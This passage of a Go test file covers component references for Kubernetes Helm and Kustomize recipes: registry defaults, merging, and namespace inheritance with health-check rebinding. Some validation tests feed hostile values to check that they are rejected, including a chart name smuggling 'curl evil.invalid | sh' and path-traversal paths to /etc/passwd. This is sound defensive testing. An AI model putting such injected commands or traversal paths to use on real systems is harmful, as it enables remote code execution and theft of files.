				DefaultChart:      "example/chart",
				DefaultVersion:    testVersion1,
			},
		}

		ref := &ComponentRef{
			Name:    "test-helm",
			Type:    ComponentTypeHelm,
			Source:  testHelmRepoCustom,
			Version: testVersion2,
		}

		ref.ApplyRegistryDefaults(config)

		// Should keep existing values
		if ref.Source != testHelmRepoCustom {
			t.Errorf("Source = %q, want %q (should not be overwritten)", ref.Source, testHelmRepoCustom)
		}
		if ref.Version != testVersion2 {
			t.Errorf("Version = %q, want %q (should not be overwritten)", ref.Version, testVersion2)
		}
	})

	t.Run("kustomize defaults applied", func(t *testing.T) {
		const (
			kustomizeSource = "https://github.com/example/repo"
			kustomizePath   = "deploy/production"
			kustomizeTag    = "v1.0.0"
		)

		config := &ComponentConfig{
			Name:        "test-kustomize",
			DisplayName: "Test Kustomize",
			Kustomize: KustomizeConfig{
				DefaultSource: kustomizeSource,
				DefaultPath:   kustomizePath,
				DefaultTag:    kustomizeTag,
			},
		}

		ref := &ComponentRef{
			Name: "test-kustomize",
			// Type, Source, Tag, Path are empty - should be filled from defaults
		}

		ref.ApplyRegistryDefaults(config)

		if ref.Type != ComponentTypeKustomize {
			t.Errorf("Type = %v, want %v", ref.Type, ComponentTypeKustomize)
		}
		if ref.Source != kustomizeSource {
			t.Errorf("Source = %q, want %q", ref.Source, kustomizeSource)
		}
		if ref.Tag != kustomizeTag {
			t.Errorf("Tag = %q, want %q", ref.Tag, kustomizeTag)
		}
		if ref.Path != kustomizePath {
			t.Errorf("Path = %q, want %q", ref.Path, kustomizePath)
		}
	})

	t.Run("kustomize defaults not overwritten", func(t *testing.T) {
		const (
			kustomizeSource       = "https://github.com/example/repo"
			kustomizePath         = "deploy/production"
			kustomizeTag          = "v1.0.0"
			kustomizeSourceCustom = "https://github.com/custom/repo"
			kustomizePathCustom   = "deploy/staging"
			kustomizeTagCustom    = "v2.0.0"
		)

		config := &ComponentConfig{
			Name:        "test-kustomize",
			DisplayName: "Test Kustomize",
			Kustomize: KustomizeConfig{
				DefaultSource: kustomizeSource,
				DefaultPath:   kustomizePath,
				DefaultTag:    kustomizeTag,
			},
		}

		ref := &ComponentRef{
			Name:   "test-kustomize",
			Type:   ComponentTypeKustomize,
			Source: kustomizeSourceCustom,
			Tag:    kustomizeTagCustom,
			Path:   kustomizePathCustom,
		}

		ref.ApplyRegistryDefaults(config)

		// Should keep existing values
		if ref.Source != kustomizeSourceCustom {
			t.Errorf("Source = %q, want %q (should not be overwritten)", ref.Source, kustomizeSourceCustom)
		}
		if ref.Tag != kustomizeTagCustom {
			t.Errorf("Tag = %q, want %q (should not be overwritten)", ref.Tag, kustomizeTagCustom)
		}
		if ref.Path != kustomizePathCustom {
			t.Errorf("Path = %q, want %q (should not be overwritten)", ref.Path, kustomizePathCustom)
		}
	})

	t.Run("nil config is safe", func(t *testing.T) {
		ref := &ComponentRef{
			Name: "test",
		}

		// Should not panic
		ref.ApplyRegistryDefaults(nil)

		// Values should be unchanged
		if ref.Type != "" {
			t.Errorf("Type = %q, want empty", ref.Type)
		}
	})

	t.Run("explicit type preserved", func(t *testing.T) {
		// Test that if a ComponentRef already has a type set, it's not changed
		config := &ComponentConfig{
			Name:        "test-helm",
			DisplayName: "Test Helm",
			Helm: HelmConfig{
				DefaultRepository: "https://charts.example.com",
			},
		}

		ref := &ComponentRef{
			Name: "test-helm",
			Type: ComponentTypeKustomize, // Explicit type set
		}

		ref.ApplyRegistryDefaults(config)

		// Type should not be changed
		if ref.Type != ComponentTypeKustomize {
			t.Errorf("Type = %v, want %v (should preserve explicit type)", ref.Type, ComponentTypeKustomize)
		}
		// Since type is Kustomize, Helm defaults should NOT be applied
		if ref.Source != "" {
			t.Errorf("Source = %q, want empty (helm defaults should not apply to kustomize type)", ref.Source)
		}
	})
}

// TestComponentRefMergeNamespaceAndChart verifies that Namespace and Chart fields
// are correctly merged when merging ComponentRefs (overlay into base).
func TestComponentRefMergeNamespaceAndChart(t *testing.T) {
	const gpuOp = "gpu-operator"

	t.Run("namespace and chart inherited from base", func(t *testing.T) {
		base := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:      gpuOp,
					Namespace: gpuOp,
					Chart:     gpuOp,
					Type:      ComponentTypeHelm,
					Version:   "v1.0.0",
				},
			},
		}

		const overlayVersion = "v2.0.0"
		overlay := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:    gpuOp,
					Version: overlayVersion,
				},
			},
		}

		base.Merge(&overlay)

		comp := base.ComponentRefs[0]
		if comp.Namespace != gpuOp {
			t.Errorf("Namespace = %q, want %q (should be inherited from base)", comp.Namespace, gpuOp)
		}
		if comp.Chart != gpuOp {
			t.Errorf("Chart = %q, want %q (should be inherited from base)", comp.Chart, gpuOp)
		}
		if comp.Version != overlayVersion {
			t.Errorf("Version = %q, want %q (should be from overlay)", comp.Version, overlayVersion)
		}
	})

	t.Run("namespace and chart overridden by overlay", func(t *testing.T) {
		const customNS = "custom-ns"
		const customChart = "custom-chart"

		base := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:      gpuOp,
					Namespace: gpuOp,
					Chart:     gpuOp,
					Type:      ComponentTypeHelm,
					Version:   "v1.0.0",
				},
			},
		}

		overlay := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:      gpuOp,
					Namespace: customNS,
					Chart:     customChart,
				},
			},
		}

		base.Merge(&overlay)

		comp := base.ComponentRefs[0]
		if comp.Namespace != customNS {
			t.Errorf("Namespace = %q, want %q (should be from overlay)", comp.Namespace, customNS)
		}
		if comp.Chart != customChart {
			t.Errorf("Chart = %q, want %q (should be from overlay)", comp.Chart, customChart)
		}
	})
}

// TestComponentRefApplyRegistryDefaults_NamespaceAndChart verifies that
// ApplyRegistryDefaults populates Namespace and Chart from HelmConfig.
func TestComponentRefApplyRegistryDefaults_NamespaceAndChart(t *testing.T) {
	const gpuOp = "gpu-operator"

	t.Run("namespace and chart applied from registry", func(t *testing.T) {
		config := &ComponentConfig{
			Name:        gpuOp,
			DisplayName: gpuOp,
			Helm: HelmConfig{
				DefaultRepository: "https://helm.ngc.nvidia.com/nvidia",
				DefaultChart:      "nvidia/gpu-operator",
				DefaultNamespace:  gpuOp,
			},
		}

		ref := &ComponentRef{Name: gpuOp}
		ref.ApplyRegistryDefaults(config)

		if ref.Namespace != gpuOp {
			t.Errorf("Namespace = %q, want %q", ref.Namespace, gpuOp)
		}
		if ref.Chart != gpuOp {
			t.Errorf("Chart = %q, want %q", ref.Chart, gpuOp)
		}
	})

	t.Run("existing namespace and chart not overwritten", func(t *testing.T) {
		config := &ComponentConfig{
			Name:        gpuOp,
			DisplayName: gpuOp,
			Helm: HelmConfig{
				DefaultRepository: "https://helm.ngc.nvidia.com/nvidia",
				DefaultChart:      "nvidia/gpu-operator",
				DefaultNamespace:  gpuOp,
			},
		}

		ref := &ComponentRef{
			Name:      gpuOp,
			Namespace: "custom-ns",
			Chart:     "custom-chart",
		}
		ref.ApplyRegistryDefaults(config)

		if ref.Namespace != "custom-ns" {
			t.Errorf("Namespace = %q, want %q (should not be overwritten)", ref.Namespace, "custom-ns")
		}
		if ref.Chart != "custom-chart" {
			t.Errorf("Chart = %q, want %q (should not be overwritten)", ref.Chart, "custom-chart")
		}
	})

	t.Run("chart extracted from slash-separated DefaultChart", func(t *testing.T) {
		config := &ComponentConfig{
			Name:        "kube-prometheus-stack",
			DisplayName: "kube-prometheus-stack",
			Helm: HelmConfig{
				DefaultChart:     "prometheus-community/kube-prometheus-stack",
				DefaultNamespace: "nvidia-system",
			},
		}

		ref := &ComponentRef{Name: "kube-prometheus-stack"}
		ref.ApplyRegistryDefaults(config)

		if ref.Chart != "kube-prometheus-stack" {
			t.Errorf("Chart = %q, want %q (should extract after /)", ref.Chart, "kube-prometheus-stack")
		}
	})
}

// TestComponentRefApplyRegistryDefaults_HealthCheckAsserts verifies that
// ApplyRegistryDefaults does NOT load healthCheck.assertFile into HealthCheckAsserts.
// The deployment validator image is distroless and lacks the chainsaw binary,
// so loading assert content would cause runtime failures in expected-resources.
func TestComponentRefApplyRegistryDefaults_HealthCheckAsserts(t *testing.T) {
	t.Run("does not load assert file content", func(t *testing.T) {
		config := &ComponentConfig{
			Name: "test-component",
			HealthCheck: HealthCheckConfig{
				AssertFile: "checks/test-component/health-check.yaml",
			},
			Helm: HelmConfig{DefaultRepository: "https://example.com"},
		}
		ref := &ComponentRef{Name: "test-component"}
		ref.ApplyRegistryDefaults(config)

		if ref.HealthCheckAsserts != "" {
			t.Errorf("HealthCheckAsserts = %q, want empty (assert files should not be loaded in ApplyRegistryDefaults)", ref.HealthCheckAsserts)
		}
	})

	t.Run("preserves existing HealthCheckAsserts", func(t *testing.T) {
		config := &ComponentConfig{
			Name: "test-component",
			HealthCheck: HealthCheckConfig{
				AssertFile: "checks/test-component/health-check.yaml",
			},
		}
		ref := &ComponentRef{
			Name:               "test-component",
			HealthCheckAsserts: "existing-content",
		}
		ref.ApplyRegistryDefaults(config)

		if ref.HealthCheckAsserts != "existing-content" {
			t.Errorf("HealthCheckAsserts = %q, want %q (should preserve existing)", ref.HealthCheckAsserts, "existing-content")
		}
	})
}

func TestComponentRefApplyRegistryDefaults_ManifestFiles(t *testing.T) {
	registryDefaults := []string{
		"components/kueue/manifests/resource-flavor.yaml",
		"components/kueue/manifests/cluster-queue.yaml",
	}
	refDeclared := []string{"components/other/manifests/custom.yaml"}
	tests := []struct {
		name              string
		registryFiles     []string
		refFiles          []string
		wantManifestFiles []string
	}{
		{
			name:              "filled from registry defaults when ref has none",
			registryFiles:     registryDefaults,
			wantManifestFiles: registryDefaults,
		},
		{
			name:              "ref-declared manifest files win",
			registryFiles:     registryDefaults,
			refFiles:          refDeclared,
			wantManifestFiles: refDeclared,
		},
		{
			name: "no-op when registry declares none",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			config := &ComponentConfig{
				Name:          "test-helm",
				DisplayName:   "Test Helm",
				ManifestFiles: tt.registryFiles,
				Helm: HelmConfig{
					DefaultRepository: "https://charts.example.com",
				},
			}
			ref := &ComponentRef{Name: "test-helm", ManifestFiles: tt.refFiles}

			ref.ApplyRegistryDefaults(config)

			if !slices.Equal(ref.ManifestFiles, tt.wantManifestFiles) {
				t.Errorf("ManifestFiles = %v, want %v", ref.ManifestFiles, tt.wantManifestFiles)
			}
		})
	}

	t.Run("registry defaults are cloned", func(t *testing.T) {
		config := &ComponentConfig{
			Name:          "test-helm",
			DisplayName:   "Test Helm",
			ManifestFiles: registryDefaults,
			Helm: HelmConfig{
				DefaultRepository: "https://charts.example.com",
			},
		}
		ref := &ComponentRef{Name: "test-helm"}

		ref.ApplyRegistryDefaults(config)
		if !slices.Equal(ref.ManifestFiles, registryDefaults) {
			t.Fatalf("ManifestFiles = %v, want %v", ref.ManifestFiles, registryDefaults)
		}

		ref.ManifestFiles[0] = "mutated"
		if config.ManifestFiles[0] != "components/kueue/manifests/resource-flavor.yaml" {
			t.Errorf("registry config aliased: config.ManifestFiles[0] = %q", config.ManifestFiles[0])
		}
	})
}

// TestApplyInheritedIdentity verifies that a prior recipe's resolved namespaces
// survive re-resolution against a registry whose defaults have moved.
func TestApplyInheritedIdentity(t *testing.T) {
	tests := []struct {
		name   string
		refs   []ComponentRef
		prior  []ComponentRef
		wantNS map[string]string
	}{
		{
			name:   "prior namespace wins over registry default",
			refs:   []ComponentRef{{Name: "nodewright-operator", Namespace: "nodewright"}},
			prior:  []ComponentRef{{Name: "nodewright-operator", Namespace: "skyhook"}},
			wantNS: map[string]string{"nodewright-operator": "skyhook"},
		},
		{
			name:   "empty prior namespace does not clobber the default",
			refs:   []ComponentRef{{Name: "gpu-operator", Namespace: "gpu-operator"}},
			prior:  []ComponentRef{{Name: "gpu-operator", Namespace: ""}},
			wantNS: map[string]string{"gpu-operator": "gpu-operator"},
		},
		{
			name:   "component absent from prior keeps the default",
			refs:   []ComponentRef{{Name: "new-thing", Namespace: "new-thing"}},
			prior:  []ComponentRef{{Name: "gpu-operator", Namespace: "gpu-operator"}},
			wantNS: map[string]string{"new-thing": "new-thing"},
		},
		{
			name:   "nil prior is a no-op",
			refs:   []ComponentRef{{Name: "gpu-operator", Namespace: "gpu-operator"}},
			prior:  nil,
			wantNS: map[string]string{"gpu-operator": "gpu-operator"},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			refs := slices.Clone(tt.refs)
			ApplyInheritedIdentity(refs, tt.prior)
			for _, ref := range refs {
				if got := ref.Namespace; got != tt.wantNS[ref.Name] {
					t.Errorf("%s namespace = %q, want %q", ref.Name, got, tt.wantNS[ref.Name])
				}
			}
		})
	}
}

// TestApplyInheritedIdentityRegistryFields verifies that chart, source, path
// and the manifest file set survive a registry whose defaults have moved, and
// that configuration (version, tag) does not.
func TestApplyInheritedIdentityRegistryFields(t *testing.T) {
	tests := []struct {
		name  string
		ref   ComponentRef
		prior ComponentRef
		want  ComponentRef
	}{
		{
			name: "helm chart and source are restored, version is not",
			ref: ComponentRef{Name: "c", Type: ComponentTypeHelm, Chart: "new-chart",
				Source: "https://new.example", Version: "2.0.0"},
			prior: ComponentRef{Name: "c", Type: ComponentTypeHelm, Chart: "old-chart",
				Source: "https://old.example", Version: "1.0.0"},
			want: ComponentRef{Name: "c", Type: ComponentTypeHelm, Chart: "old-chart",
				Source: "https://old.example", Version: "2.0.0"},
		},
		{
			name:  "kustomize path is restored, tag is not",
			ref:   ComponentRef{Name: "c", Type: ComponentTypeKustomize, Path: "deploy/new", Tag: "v2"},
			prior: ComponentRef{Name: "c", Type: ComponentTypeKustomize, Path: "deploy/old", Tag: "v1"},
			want:  ComponentRef{Name: "c", Type: ComponentTypeKustomize, Path: "deploy/old", Tag: "v2"},
		},
		{
			name:  "a dropped manifest file is restored",
			ref:   ComponentRef{Name: "c", ManifestFiles: []string{"a.yaml"}},
			prior: ComponentRef{Name: "c", ManifestFiles: []string{"a.yaml", "b.yaml"}},
			want:  ComponentRef{Name: "c", ManifestFiles: []string{"a.yaml", "b.yaml"}},
		},
		{
			name:  "an empty prior manifest set keeps the default",
			ref:   ComponentRef{Name: "c", ManifestFiles: []string{"a.yaml"}},
			prior: ComponentRef{Name: "c"},
			want:  ComponentRef{Name: "c", ManifestFiles: []string{"a.yaml"}},
		},
		{
			name:  "a dropped pre-manifest file is restored and an added one is left out",
			ref:   ComponentRef{Name: "c", PreManifestFiles: []string{"a.yaml", "new.yaml"}},
			prior: ComponentRef{Name: "c", PreManifestFiles: []string{"a.yaml", "b.yaml"}},
			want:  ComponentRef{Name: "c", PreManifestFiles: []string{"a.yaml", "b.yaml"}},
		},
		{
			name:  "an empty prior pre-manifest set keeps the default",
			ref:   ComponentRef{Name: "c", PreManifestFiles: []string{"a.yaml"}},
			prior: ComponentRef{Name: "c"},
			want:  ComponentRef{Name: "c", PreManifestFiles: []string{"a.yaml"}},
		},
		{
			name:  "empty prior chart, source and path do not clobber the defaults",
			ref:   ComponentRef{Name: "c", Chart: "chart", Source: "https://x.example", Path: "p"},
			prior: ComponentRef{Name: "c"},
			want:  ComponentRef{Name: "c", Chart: "chart", Source: "https://x.example", Path: "p"},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			refs := []ComponentRef{tt.ref}
			if err := ApplyInheritedIdentity(refs, []ComponentRef{tt.prior}); err != nil {
				t.Fatalf("ApplyInheritedIdentity() error = %v", err)
			}
			if !reflect.DeepEqual(refs[0], tt.want) {
				t.Errorf("ref = %+v, want %+v", refs[0], tt.want)
			}
		})
	}
}

func TestApplyInheritedNamespace(t *testing.T) {
	tests := []struct {
		name           string
		kind           ComponentType
		priorNamespace string
		wantNamespace  string
	}{
		{"helm", ComponentTypeHelm, "legacy", "legacy"},
		{"kustomize", ComponentTypeKustomize, "legacy", "legacy"},
		{"empty prior namespace", ComponentTypeHelm, "", "current"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			current := ComponentRef{Name: "component", Type: tt.kind, Namespace: "current",
				Chart: "new-chart", Source: "https://new.example", Path: "deploy/new", Version: "2.0.0", Tag: "v2",
				ManifestFiles: []string{"a.yaml", "new.yaml"}, PreManifestFiles: []string{"pre-new.yaml"},
				ValuesFile: "values.yaml", Overrides: map[string]any{"fullnameOverride": "new-name"},
				HealthCheckAsserts: "metadata:\n  namespace: current\n"}
			refs := []ComponentRef{current, {Name: "new-component", Namespace: "new-namespace"}}
			prior := []ComponentRef{{Name: "component", Namespace: tt.priorNamespace,
				Chart: "old-chart", Source: "https://old.example", Path: "deploy/old", Version: "1.0.0", Tag: "v1",
				ManifestFiles: []string{"a.yaml"}, PreManifestFiles: []string{"pre-old.yaml"},
				Overrides: map[string]any{"fullnameOverride": "old-name"}},
				{Name: "removed-component", Namespace: "removed-namespace"}}
			if err := ApplyInheritedIdentityWithMode(refs, prior, InheritNamespace); err != nil {
				t.Fatal(err)
			}
			want := current
			want.Namespace = tt.wantNamespace
			if refs[0].Namespace != want.Namespace || !strings.Contains(refs[0].HealthCheckAsserts, "namespace: "+want.Namespace) {
				t.Fatalf("namespace and health check were not rebound: %+v", refs[0])
			}
			refs[0].HealthCheckAsserts = current.HealthCheckAsserts
			if !reflect.DeepEqual(refs[0], want) {
				t.Errorf("namespace-only inheritance changed other fields: got %+v, want %+v", refs[0], want)
			}
			if len(refs) != 2 || refs[1].Namespace != "new-namespace" {
				t.Errorf("inheritance changed component membership or new component defaults: %+v", refs)
			}
		})
	}
}

func TestApplyInheritedNamespaceValidation(t *testing.T) {
	tests := []struct {
		name        string
		mode        InheritMode
		prior       ComponentRef
		brokenCheck bool
		wantErr     bool
	}{
		{name: "ignores unselected identity", mode: InheritNamespace,
			prior: ComponentRef{Chart: "bad chart", Source: "bad source", Path: "../bad", ManifestFiles: []string{"../bad"}}},
		{name: "rejects selected namespace", mode: InheritNamespace, prior: ComponentRef{Namespace: "bad namespace"}, wantErr: true},
		{name: "rejects invalid mode", mode: "namespaces", wantErr: true},
		{name: "rejects empty mode", wantErr: true},
		{name: "rejects broken health check", mode: InheritNamespace, brokenCheck: true, wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			refs := []ComponentRef{{Name: "first", Namespace: "current"}, {Name: "second", Namespace: "current"}}
			if tt.brokenCheck {
				refs[1].HealthCheckAsserts = "[invalid"
			}
			before := slices.Clone(refs)
			tt.prior.Name = "second"
			if tt.prior.Namespace == "" {
				tt.prior.Namespace = "legacy"
			}
			err := ApplyInheritedIdentityWithMode(refs,
				[]ComponentRef{{Name: "first", Namespace: "legacy"}, tt.prior}, tt.mode)
			if tt.wantErr {
				if errorstest.ReportedCode(err) != errors.ErrCodeInvalidRequest {
					t.Fatalf("error = %v, want INVALID_REQUEST", err)
				}
				if !reflect.DeepEqual(refs, before) {
					t.Fatal("failed inheritance partially mutated the recipe")
				}
			} else if err != nil {
				t.Fatal(err)
			}
		})
	}
}

func TestApplyInheritedIdentityManifestFilesDoNotAlias(t *testing.T) {
	prior := []ComponentRef{{Name: "c", ManifestFiles: []string{"a.yaml"}, PreManifestFiles: []string{"pre.yaml"}}}
	refs := []ComponentRef{{Name: "c"}}
	if err := ApplyInheritedIdentity(refs, prior); err != nil {
		t.Fatalf("ApplyInheritedIdentity() error = %v", err)
	}
	refs[0].ManifestFiles[0] = "mutated.yaml"
	if prior[0].ManifestFiles[0] != "a.yaml" {
		t.Error("mutating the inherited set changed the prior recipe's slice")
	}
	refs[0].PreManifestFiles[0] = "mutated.yaml"
	if prior[0].PreManifestFiles[0] != "pre.yaml" {
		t.Error("mutating the inherited pre-manifest set changed the prior recipe's slice")
	}
}

func TestApplyInheritedIdentityRejects(t *testing.T) {
	tests := []struct {
		name    string
		refs    []ComponentRef
		prior   ComponentRef
		wantErr string
	}{
		{"chart with shell metacharacters", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Chart: "x; curl evil.invalid | sh"}, "valid chart name"},
		{"chart with a newline", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Chart: "chart\nkind: evil"}, "valid chart name"},
		{"chart with a path separator", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Chart: "repo/chart"}, "valid chart name"},
		{"chart with uppercase and underscore", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Chart: "My_Chart"}, "valid chart name"},
		{"source with whitespace", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Source: "https://x.example evil"}, "valid source"},
		{"path escaping the source", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", Path: "../../etc"}, "valid path"},
		{"manifest file escaping the data root", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", ManifestFiles: []string{"../../etc/passwd"}}, "valid path"},
		{"absolute manifest file", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", ManifestFiles: []string{"/etc/passwd"}}, "valid path"},
		{"pre-manifest file escaping the data root", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", PreManifestFiles: []string{"../../etc/passwd"}}, "pre-manifest file"},
		{"absolute pre-manifest file", []ComponentRef{{Name: "c"}},
			ComponentRef{Name: "c", PreManifestFiles: []string{"/etc/passwd"}}, "pre-manifest file"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ApplyInheritedIdentity(tt.refs, []ComponentRef{tt.prior})
			if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
				t.Errorf("error = %v, want it to contain %q", err, tt.wantErr)
			}
		})
	}
}

func TestApplyInheritedIdentityTypeFlipKeepsOnlyNamespace(t *testing.T) {
	refs := []ComponentRef{
		{Name: "flipped", Type: ComponentTypeKustomize, Namespace: "new", Path: "deploy/new", Source: "https://new.example",
			ManifestFiles: []string{"new.yaml"}},
		{Name: "steady", Type: ComponentTypeHelm, Namespace: "new", Chart: "new-chart"},
	}
	prior := []ComponentRef{
		{Name: "flipped", Type: ComponentTypeHelm, Namespace: "old", Chart: "old-chart", Source: "https://old.example",
			ManifestFiles: []string{"old.yaml"}},
		{Name: "steady", Type: ComponentTypeHelm, Namespace: "old", Chart: "old-chart"},
	}
	want := []ComponentRef{
		{Name: "flipped", Type: ComponentTypeKustomize, Namespace: "old", Path: "deploy/new", Source: "https://new.example",
			ManifestFiles: []string{"new.yaml"}},
		{Name: "steady", Type: ComponentTypeHelm, Namespace: "old", Chart: "old-chart"},
	}
	if err := ApplyInheritedIdentity(refs, prior); err != nil {
		t.Fatalf("ApplyInheritedIdentity() error = %v, want a type flip not to fail the other components", err)
	}
	if !reflect.DeepEqual(refs, want) {
		t.Errorf("refs = %+v, want %+v", refs, want)
	}
}

func TestApplyInheritedIdentityLeavesRefsUnmodifiedOnError(t *testing.T) {
	refs := []ComponentRef{
		{Name: "a", Namespace: "new-a", Chart: "new-a", ManifestFiles: []string{"new.yaml"}},
		{Name: "b", Namespace: "new-b"},
	}
	want := []ComponentRef{
		{Name: "a", Namespace: "new-a", Chart: "new-a", ManifestFiles: []string{"new.yaml"}},
		{Name: "b", Namespace: "new-b"},
	}
	prior := []ComponentRef{
		{Name: "a", Namespace: "old-a", Chart: "old-a", ManifestFiles: []string{"old.yaml"}},
		{Name: "b", Chart: "x; curl evil.invalid | sh"},
	}
	if err := ApplyInheritedIdentity(refs, prior); err == nil {
		t.Fatal("ApplyInheritedIdentity() error = nil, want a rejection of component b")
	}
	if !reflect.DeepEqual(refs, want) {
		t.Errorf("refs = %+v after a rejected artifact, want them unmodified: %+v", refs, want)
	}
}

func TestApplyInheritedIdentityIgnoresInvalidUnmatchedPrior(t *testing.T) {
	refs := []ComponentRef{{Name: "c", Namespace: "ns", Chart: "chart"}}
	prior := []ComponentRef{{Name: "gone", Chart: "x; curl evil.invalid | sh"}}
	if err := ApplyInheritedIdentity(refs, prior); err != nil {
		t.Fatalf("ApplyInheritedIdentity() error = %v, want nil for a prior component absent from the recipe", err)
	}
	if refs[0].Namespace != "ns" || refs[0].Chart != "chart" {
		t.Errorf("refs[0] = %+v, want defaults unchanged", refs[0])
	}
}

// TestApplyInheritedIdentityRebindsHealthCheck pins the interaction between the
// two halves of --inherit-from: a health check is static YAML naming wherever
// the registry currently puts the component, so a preserved namespace that left
// the assertions behind would fail validation against the very deployment
// inheritance just kept in place.
//
// The kube-system assertion is the control. A check may legitimately assert
// against a namespace the component does not live in, and those must survive.
func TestApplyInheritedIdentityRebindsHealthCheck(t *testing.T) {
	const check = `apiVersion: chainsaw.kyverno.io/v1alpha1
kind: Test
spec:
  steps:
    - name: validate-deployment-exists
      try:
        - assert:
            resource:
              apiVersion: apps/v1
              kind: Deployment
              metadata:
                name: skyhook-operator-controller-manager
                namespace: nodewright
    - name: validate-unrelated-namespace
      try:
        - assert:
            resource:
              apiVersion: apps/v1
              kind: DaemonSet
              metadata:
                name: kube-proxy
                namespace: kube-system
`

	refs := []ComponentRef{{
		Name:               "nodewright-operator",
		Namespace:          "nodewright",
		HealthCheckAsserts: check,
	}}
	prior := []ComponentRef{{Name: "nodewright-operator", Namespace: "skyhook"}}

	if err := ApplyInheritedIdentity(refs, prior); err != nil {
		t.Fatalf("ApplyInheritedIdentity() error = %v", err)
	}
	if got := refs[0].Namespace; got != "skyhook" {
		t.Fatalf("namespace = %q, want skyhook", got)
	}
	if strings.Contains(refs[0].HealthCheckAsserts, "namespace: nodewright") {
		t.Errorf("health check still asserts the registry namespace:\n%s", refs[0].HealthCheckAsserts)
	}
	if !strings.Contains(refs[0].HealthCheckAsserts, "namespace: skyhook") {
		t.Errorf("health check does not assert the inherited namespace:\n%s", refs[0].HealthCheckAsserts)
	}
	if !strings.Contains(refs[0].HealthCheckAsserts, "namespace: kube-system") {
		t.Errorf("unrelated namespace assertion was rewritten:\n%s", refs[0].HealthCheckAsserts)
	}
}

// TestApplyInheritedIdentityRebindsEveryDocument pins that rebinding preserves
// a multi-document health check. Nothing restricts the field to one document,
// and decoding only the first would silently drop the rest on re-serialization,
// leaving a check that passes without verifying what it claims to. The second
// document also holds the only matching namespace, so a first-document-only
// implementation would additionally fail to rebind at all.
func TestApplyInheritedIdentityRebindsEveryDocument(t *testing.T) {
	const check = `apiVersion: chainsaw.kyverno.io/v1alpha1
kind: Test
metadata:
  name: first-doc
spec:
  steps:
    - name: unrelated
      try:
        - assert:
            resource:
              kind: DaemonSet
              metadata:
                namespace: kube-system
---
apiVersion: chainsaw.kyverno.io/v1alpha1
kind: Test
metadata:
  name: second-doc
spec:
  steps:
    - name: operator
      try:
        - assert:
            resource:
              kind: Deployment
              metadata:
                namespace: nodewright
`

	refs := []ComponentRef{{
		Name:               "nodewright-operator",
		Namespace:          "nodewright",
		HealthCheckAsserts: check,
	}}
	prior := []ComponentRef{{Name: "nodewright-operator", Namespace: "skyhook"}}

	if err := ApplyInheritedIdentity(refs, prior); err != nil {
		t.Fatalf("ApplyInheritedIdentity() error = %v", err)
	}
	got := refs[0].HealthCheckAsserts
	if !strings.Contains(got, "first-doc") {
		t.Errorf("the first document was dropped:\n%s", got)
	}
	if !strings.Contains(got, "second-doc") {
		t.Errorf("the second document was dropped:\n%s", got)
	}
	if !strings.Contains(got, "namespace: skyhook") {
		t.Errorf("the second document's namespace was not rebound:\n%s", got)
	}
	if !strings.Contains(got, "namespace: kube-system") {
		t.Errorf("an unrelated namespace was rewritten:\n%s", got)
	}
}

// TestApplyInheritedIdentityLeavesRefIntactOnRebindFailure pins the all-or-
// nothing contract: a ref changes both its namespace and its health check, or
// neither. Assigning the namespace first would leave the new value beside
// assertions still naming the old one, and the "already inherited" guard would
// then skip the ref on a retry, stranding the stale YAML permanently.
func TestApplyInheritedIdentityLeavesRefIntactOnRebindFailure(t *testing.T) {
	refs := []ComponentRef{{
		Name:      "nodewright-operator",
		Namespace: "nodewright",
		// Not parseable as YAML, so rebinding cannot succeed.
		HealthCheckAsserts: "spec:\n  steps:\n   - bad\n  indent: [oops\n",
	}}
	prior := []ComponentRef{{Name: "nodewright-operator", Namespace: "skyhook"}}

	err := ApplyInheritedIdentity(refs, prior)
	if err == nil {
		t.Fatal("ApplyInheritedIdentity() = nil error, want a parse failure")
	}
	if got := refs[0].Namespace; got != "nodewright" {
		t.Errorf("namespace = %q, want it left at nodewright: a failed rebind must not "+
			"half-apply the inheritance", got)
	}
}

// TestComponentRefMergeWithPath verifies that the Path field is correctly merged
// when merging ComponentRefs (overlay into base).
func TestComponentRefMergeWithPath(t *testing.T) {
	t.Run("path inherited from base", func(t *testing.T) {
		base := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:   "my-kustomize-app",
					Type:   ComponentTypeKustomize,
					Source: "https://github.com/example/repo",
					Path:   "deploy/production",
					Tag:    "v1.0.0",
				},
			},
		}

		// Overlay only specifies name and new tag
		overlay := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name: "my-kustomize-app",
					Tag:  "v2.0.0",
				},
			},
		}

		base.Merge(&overlay)

		if len(base.ComponentRefs) != 1 {
			t.Fatalf("expected 1 component, got %d", len(base.ComponentRefs))
		}

		comp := base.ComponentRefs[0]

		// Path should be inherited from base
		if comp.Path != "deploy/production" {
			t.Errorf("Path = %q, want %q (should be inherited from base)", comp.Path, "deploy/production")
		}
		// Tag should be overridden by overlay
		if comp.Tag != "v2.0.0" {
			t.Errorf("Tag = %q, want %q (should be from overlay)", comp.Tag, "v2.0.0")
		}
	})

	t.Run("path overridden by overlay", func(t *testing.T) {
		base := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name:   "my-kustomize-app",
					Type:   ComponentTypeKustomize,
					Source: "https://github.com/example/repo",
					Path:   "deploy/production",
					Tag:    "v1.0.0",
